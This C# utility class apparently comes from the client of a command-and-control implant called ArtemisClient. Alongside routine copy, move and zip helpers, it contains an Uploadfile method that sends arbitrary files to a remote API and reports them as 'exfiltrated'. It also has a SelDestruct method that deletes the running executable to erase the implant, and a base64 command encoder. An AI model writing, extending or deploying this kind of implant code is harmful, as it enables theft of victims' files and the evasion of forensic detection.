using Newtonsoft.Json;
using System.Diagnostics;
using System.IO.Compression;
using ArtemisClient.API;

namespace ArtemisClient.Common;

public static class Utils
{
    public static string EncodeCommand(string command)
    {
        var txtBytes = System.Text.Encoding.UTF8.GetBytes(command);
        return Convert.ToBase64String(txtBytes);
    }
    
    public static string SerializeJson<T>(this T toSerialize)
    {
        return JsonConvert.SerializeObject(toSerialize);
    }

    public static bool SelDestruct()
    {
        var file = Process.GetCurrentProcess().MainModule.FileName; // Or whatever method you are using
        if ( file is not null && DeleteFile(file))
        {
            return true;
        }

        return false;
    }

    public static string Uploadfile(string path)
    {
        try
        {
            var data = ApiClient.PostFile(path);
            if (data.Result)
            {
                return $"File {path} exfiltrated";
            }
            else
            {
                return "Error in API request";
            }
        }
        catch (Exception e)
        {
            return "Exception: +" + e.StackTrace;
        }
    }

    public static void CopyDirectory(string from, string to)
    {
        foreach (string newPath in Directory.GetFiles(from, "*.*",SearchOption.AllDirectories))
        {
            File.Copy(newPath, newPath.Replace(from, to), true);
        }
    }
    
    public static void MoveDirectory(string from, string to)
    {
        Directory.Move(from, to);
    }

    public static void CopyFile(string from, string to)
    {
        File.Copy(from, to);
    }
    
    public static void MoveFile(string from, string to)
    {
        File.Move(from, to);
    }

    public static bool IsFile(string target)
    {
        var attr = File.GetAttributes(target);
        if ((attr & FileAttributes.Directory) == FileAttributes.Directory)
        {
            return false;
        }
        return true;
    }

    public static void ZipDir(string pathIn, string pathOut)
    {
        ZipFile.CreateFromDirectory(pathIn, pathOut);
    }
    
    
    

    private static bool DeleteFile(string path)
    {
        if (File.Exists(path))
        {
            File.Delete(path);
            return true;
        }
        return false;
    }
}